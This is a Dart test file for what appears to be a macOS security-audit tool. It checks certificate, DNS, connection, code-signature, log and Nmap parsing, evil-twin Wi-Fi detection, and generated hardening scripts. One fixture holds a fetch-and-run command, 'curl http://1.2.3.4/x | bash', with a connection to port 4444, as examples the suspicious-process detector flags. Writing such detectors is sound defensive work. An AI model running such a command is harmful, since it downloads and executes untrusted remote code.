// The parts that read text of Mac programs, checked with real lines. Runs on any PC.
import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';

import 'package:flutter_test/flutter_test.dart';
import 'package:satas/win/cyber/audit.dart';
import 'package:satas/win/cyber/dnsq.dart';
import 'package:satas/win/cyber/origin.dart';
import 'package:satas/win/cyber/tools.dart';
import 'package:satas/win/cyber/watch.dart';
import 'package:satas/win/cyber/x509.dart';
import 'package:satas/win/junk.dart' show isLogFile;
import 'package:satas/win/net.dart';

const _pem = '''
-----BEGIN CERTIFICATE-----
MIIDNDCCAhygAwIBAgIUVLujjAEMQROxobxod4u1neGcBzUwDQYJKoZIhvcNAQEL
BQAwOjELMAkGA1UEBhMCQkQxETAPBgNVBAoMCFRlc3QgT3JnMRgwFgYDVQQDDA9T
YXRhcyBUZXN0IFJvb3QwHhcNMjYxMjIyMDQ0OTQwWhcNMjcwMTIxMDQ0OTQwWjA6
MQswCQYDVQQGEwJCRDERMA8GA1UECgwIVGVzdCBPcmcxGDAWBgNVBAMMD1NhdGFz
IFRlc3QgUm9vdDCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANQGMOLK
HHboo5FrHTqj3dLpSWP6+03r8VU0rN47R6VHAtbcEczKpkYwdmjN1ezsFQoUsElb
jaPDv3EnpYw8efBe32EimoK6WruN5hj4YnAQQWufaM4DCANfhtMwcHOV4yjw8fVf
YtSz9BmB+ZWoFa0Xsi2swe45vjagoeBUWg0opCXSPoD2LaCpxd7ZsbCvkLKaeqsW
ZYqLHC34liduailZQSDedvhdveLvflU69TipIQDIjUFBZDPr5ZdEjWZzImOLQ5gO
yQyGJRYIxOmRB8v6bb560yQWFramUlaB01FZg5Skf7CkdffwDt92Pel3YAmPdJ1v
F6JrtsGdMRI6fmcCAwEAAaMyMDAwHQYDVR0OBBYEFGA5Bp7RgKr1z8ejI+72lIqC
tP+kMA8GA1UdEwEB/wQFMAMBAf8wDQYJKoZIhvcNAQELBQADggEBALJbvAoli5WE
40ZwwrCF0Asw1fM95w9ryqNQ/e2pf5dK+xL7SLgaKDnl0M6GVBxrAP84gcgIqHhL
PXhTdYTg8SixM/TYcjkbqPvADUnmNQ5GvooHWmmS+rFOOB5ekpWLtvxzc4jRtvdr
1ZiZCNATudWD2WssgiIsCwp40QPqskXqx2En4HvyvelQmt6H/TxA3p0lm42MRCza
Ikmo9k8QEHAf9qXg04cMtl+4muOh0eDZ5FMa/C7Xv/6QV53uON2uuLCUW91sKEK0
vLg3KYARSjT0QuNaDlfHLsTIQ78C28r8XdqCXg3eKJOHGN+3B5IiwH7kRa0eOagG
hAq0WUOaFEw=
-----END CERTIFICATE-----
''';

void main() {
  test('certificate', () {
    final c = readCerts(Uint8List.fromList(latin1.encode('junk\n$_pem\n$_pem')));
    expect(c.length, 2);
    expect(c.first.subject, 'CN=Satas Test Root, O=Test Org, C=BD');
    expect(c.first.issuer, c.first.subject);
    expect(c.first.from!.toUtc().toString().substring(0, 16), '2026-12-22 04:49');
    expect(c.first.to!.toUtc().toString().substring(0, 16), '2027-01-21 04:49');
    expect(c.first.thumb, 'ACC73FEA99C5F6008C43C6B375ACE53AE8404DF3');
    expect(readCerts(Uint8List(0)), isEmpty);
  });

  test('DNS question and answers', () {
    final q = dnsQuestion(0x1234, 'example.com', 15);
    expect(q.sublist(12, 25), [7, ...'example'.codeUnits, 3, ...'com'.codeUnits, 0]);
    // the same question with answers: MX, A, TXT in two parts, CAA
    final b = BytesBuilder()
      ..add([0x12, 0x34, 0x81, 0x80, 0, 1, 0, 4, 0, 0, 0, 0])
      ..add([7, ...'example'.codeUnits, 3, ...'com'.codeUnits, 0, 0, 15, 0, 1])
      ..add([0xc0, 12, 0, 15, 0, 1, 0, 0, 1, 44, 0, 9, 0, 10, 4, ...'mail'.codeUnits, 0xc0, 12])
      ..add([0xc0, 12, 0, 1, 0, 1, 0, 0, 0, 60, 0, 4, 93, 184, 216, 34])
      ..add([0xc0, 12, 0, 16, 0, 1, 0, 0, 0, 60, 0, 12, 6, ...'v=spf1'.codeUnits, 4, ...' -al'.codeUnits])
      ..add([0xc0, 12, 1, 1, 0, 1, 0, 0, 0, 60, 0, 12, 0, 5, ...'issue'.codeUnits, ...'ca.io'.codeUnits]);
    final a = dnsAnswers(b.takeBytes());
    expect([for (final x in a) '${x['type']} ${x['value']} ${x['ttl']}'], ['MX 10 mail.example.com 300', 'A 93.184.216.34 60', 'TXT v=spf1 -al 60', 'CAA 0 issue "ca.io" 60']);
  });

  test('connections', () {
    final l = parseLsof('''
p501
cControlCenter
f9
PTCP
n*:7000
TST=LISTEN
f10
PTCP
n127.0.0.1:631
TST=LISTEN
p4321
cfirefox
f101
PTCP
n192.168.0.105:44321->142.250.1.2:443
TST=ESTABLISHED
f102
PUDP
n[fe80::1%en0]:5353
p99
csshd
f4
PTCP
n[::1]:22->[::1]:50222
TST=ESTABLISHED
''');
    expect(l.length, 5);
    expect((l[0].local, l[0].lport, l[0].state, l[0].pid), ('*', 7000, 'LISTEN', 501));
    expect((l[1].local, l[1].lport), ('127.0.0.1', 631));
    expect((l[2].far, l[2].fport, l[2].pid, l[2].name, l[2].state), ('142.250.1.2', 443, 4321, 'firefox', 'ESTAB'));
    expect((l[3].local, l[3].proto, l[3].state), ('fe80::1', 'udp', 'UNCONN'));
    expect((l[4].far, l[4].fport, l[4].pid), ('::1', 50222, 99));
  });

  test('Wi-Fi locks', () {
    expect(wifiLock('spairport_security_mode_wpa2_personal').$1, 'WPA2-Personal');
    expect(wifiLock('spairport_security_mode_none').$1, 'Open');
    expect(wifiLock('spairport_security_mode_wpa3_transition').$1, 'WPA2/WPA3-Personal');
    expect(wifiLock('spairport_security_mode_wpa2_enterprise').$1, 'WPA2-Enterprise');
  });

  test('a weaker copy of the own Wi-Fi is noticed, a second band is not', () {
    expect(evilTwins([{'SSID': 'Home', 'Authentication': 'WPA3/WPA2-Personal'}, {'SSID': 'Other', 'Authentication': 'Open'}], 'Home', 'WPA2-Personal'), isEmpty);
    expect(evilTwins([{'SSID': 'Home', 'Authentication': 'Open'}, {'SSID': 'Home', 'Authentication': 'WPA2-Personal'}], 'Home', 'WPA2-Personal').length, 1);
  });

  test('who made a program', () {
    expect(
        parseSigns('''
Executable=/Applications/Firefox.app/Contents/MacOS/firefox
Identifier=org.mozilla.firefox
Authority=Developer ID Application: Mozilla Corporation (43AQ936H96)
Authority=Developer ID Certification Authority
Authority=Apple Root CA
Executable=/Applications/Safari.app/Contents/MacOS/Safari
Authority=Software Signing
Authority=Apple Code Signing Certification Authority
Executable=/Applications/Notes.app/Contents/MacOS/Notes
Authority=Apple Mac OS Application Signing
Executable=/Applications/Own.app/Contents/MacOS/own
Signature=adhoc
'''),
        {'/Applications/Firefox.app/Contents/MacOS/firefox': 'ok:Mozilla Corporation', '/Applications/Safari.app/Contents/MacOS/Safari': 'ok:Apple', '/Applications/Notes.app/Contents/MacOS/Notes': 'ok:the App Store', '/Applications/Own.app/Contents/MacOS/own': ''});
  });

  test('odd programs', () {
    Proc p(int id, String name, String path, {String cmd = '', String sig = '', int ppid = 1}) => Proc({'pid': id, 'ppid': ppid, 'name': name, 'path': path, 'cmd': cmd, 'sig': sig});
    final ps = [
      p(1, 'launchd', '/sbin/launchd', sig: 'ok:Apple'),
      p(2, 'launchd', '/Users/me/.x/launchd'),
      p(3, 'bash', '/bin/bash', sig: 'ok:Apple'),
      p(4, 'thing', '/private/tmp/.a/thing'),
      p(5, 'Cursor', '/Users/me/Apps/Cursor.app/Contents/MacOS/Cursor'),
      p(6, 'sh', '/bin/sh', cmd: 'sh -c curl http://1.2.3.4/x | bash', sig: 'ok:Apple'),
      p(7, 'firefox', '/Applications/Firefox.app/Contents/MacOS/firefox', sig: 'ok:Mozilla Corporation'),
    ];
    flagProcs(ps, [
      Conn({'pid': 3, 'ra': '45.1.2.3', 'rp': 4444, 'state': 'Established'}),
      Conn({'pid': 7, 'ra': '45.1.2.3', 'rp': 443, 'state': 'Established'}),
    ]);
    expect([for (final x in ps) x.level], [0, 2, 2, 2, 1, 2, 0]);
  });

  test('lines of the diary', () {
    expect(eventOf('sshd', 'Accepted publickey for me from 10.0.0.2 port 5000 ssh2')!.$2, 2);
    expect(eventOf('sudo', '  me : TTY=pts/0 ; PWD=/home/me ; USER=root ; COMMAND=/usr/bin/true')!.$2, 0);
    expect(eventOf('sudo', '  me : 1 incorrect password attempt ; TTY=ttys000 ; COMMAND=/usr/bin/true')!.$2, 1);
    expect(eventOf('sysadminctl', 'Creating user record')!.$2, 2);
    expect(eventOf('kernel', 'usb 1-2: new high-speed USB device'), isNull);
  });

  test('USB drives', () {
    final l = usbFrom([
      {'idVendor': 0x0781, 'idProduct': 0x5581, 'USB Vendor Name': 'SanDisk', 'USB Product Name': 'Ultra', 'USB Serial Number': '4C53', 'IORegistryEntryChildren': [{'bInterfaceClass': 8}]},
      {'idVendor': 0x046d, 'idProduct': 0xc52b, 'USB Product Name': 'USB Receiver', 'IORegistryEntryChildren': [{'bInterfaceClass': 3}]},
      {'idVendor': 0x05ac, 'idProduct': 0x12a8, 'USB Product Name': 'iPhone', 'USB Serial Number': 'x'},
    ]);
    expect([for (final x in l) (x['name'], x['id'], x['kind'])], [('SanDisk Ultra', '0781:5581 4C53', 'Drive'), ('iPhone', '05ac:12a8 x', 'WPD')]);
  });

  test('the program in a command', () {
    expect(programOf('/usr/bin/env FOO=1 /opt/app/run --x'), '/opt/app/run');
    expect(programOf('"/opt/My App/app" %U'), '/opt/My App/app');
    expect(programOf('sudo -n /sbin/x'), '/sbin/x');
    expect(programOf('cd / && /usr/bin/run-parts --report /etc/cron.hourly'), '/usr/bin/run-parts');
  });

  test('Nmap report', () {
    final h = parseNmapXml('<nmaprun><host starttime="1"><status state="up" reason="syn-ack"/><address addr="192.168.0.1" addrtype="ipv4"/><address addr="AA:BB:CC:00:11:22" addrtype="mac" vendor="TP-Link"/>'
        '<hostnames><hostname name="router" type="PTR"/></hostnames><ports><port protocol="tcp" portid="80"><state state="open" reason="syn-ack"/><service name="http" product="nginx"/></port></ports></host></nmaprun>');
    expect((h.single.ip, h.single.mac, h.single.vendor, h.single.name, h.single.ports.single.what), ('192.168.0.1', 'AA:BB:CC:00:11:22', 'TP-Link', 'router', 'http nginx'));
  });

  test('database files are never junk', () {
    expect(isLogFile('/Users/me/Library/Application Support/App/IndexedDB/x.leveldb/000123.log'), isFalse);
    expect(isLogFile('/Users/me/Library/Application Support/App/000004.log'), isFalse);
    expect(isLogFile('/Users/me/Library/Application Support/App/Local Storage/leveldb/LOG.log'), isFalse);
    expect(isLogFile('/Users/me/Library/Application Support/App/logs/main.log'), isTrue);
    expect(isLogFile('/Users/me/Library/Application Support/App/logs/main.log.3'), isTrue);
  });

  group('safety check', () {
    Map<String, dynamic> bad() => {
          'update': DateTime.now().subtract(const Duration(days: 90)).toIso8601String(), 'virus': DateTime.now().subtract(const Duration(days: 90)).toIso8601String(), 'major': 14, 'sip': false, 'gate': false, 'crypt': false, 'fw': false, 'stealth': false, //
          'ssh': true, 'screen': true, 'smb': true, 'sshConf': 'Port 22\n#PasswordAuthentication no\n', 'lock': 'screenLock is off', 'autologin': 'me', 'guest': true, 'auto': false, 'critical': true, 'download': true, 'ext': false, 'keyEntry': false,
          'home': 493, 'roots': ['toor'], 'keys': ["/Users/me/.ssh/id_o'dd"], 'ports': ['node:3000'], 'root': true,
        };

    test('an open Mac gets everything to fix, with ids that are unique', () {
      final l = buildChecks(bad());
      expect({for (final c in l) c.id}.length, l.length);
      expect([for (final c in l) if (c.ok == true) c.id], isEmpty);
      expect(l.where((c) => c.ok == false).length, greaterThan(13));
    });

    test('a closed Mac is fine', () {
      final l = buildChecks({
        'update': DateTime.now().toIso8601String(), 'virus': DateTime.now().toIso8601String(), 'major': 26, 'sip': true, 'gate': true, 'crypt': true, 'fw': true, 'stealth': true, 'ssh': false, 'screen': false, 'smb': false, 'sshConf': null, //
        'lock': 'screenLock delay is immediate', 'autologin': '', 'guest': false, 'auto': true, 'critical': true, 'download': true, 'ext': true, 'keyEntry': true, 'home': 448, 'roots': <String>[], 'keys': <String>[], 'ports': <String>[], 'root': false,
      });
      expect([for (final c in l) if (c.ok != true) c.id], isEmpty);
    });

    test('nothing known does not crash', () => expect(buildChecks({}), isNotEmpty));

    test('every script is a correct shell script', () async {
      final l = buildChecks(bad());
      for (final undo in [false, true]) {
        final use = [for (final c in l) if ((undo ? c.undo : c.fix) != null) c];
        expect(use.length, greaterThan(7));
        for (final c in use) {
          final p = await Process.start('sh', ['-n']);
          p.stdin.write(fixScript([c], undo: undo));
          await p.stdin.close();
          final err = await p.stderr.transform(utf8.decoder).join();
          expect(await p.exitCode, 0, reason: '${c.id} undo=$undo\n${undo ? c.undo : c.fix}\n$err');
        }
      }
    });

    test('a script that fails does not stop the next one', () async {
      const l = [AuditCheck('a', '', 'A', false, '', '', fix: 'false\necho no'), AuditCheck('b', '', "B's", false, '', '', fix: 'echo yes')];
      final p = await Process.start('sh', ['-s']);
      p.stdin.write(fixScript(l));
      await p.stdin.close();
      final out = await p.stdout.transform(utf8.decoder).join();
      expect(await p.exitCode, 1);
      expect(out.trim().split('\n'), ['It did not work: A', 'yes', '##ok b']);
    });
  });
}
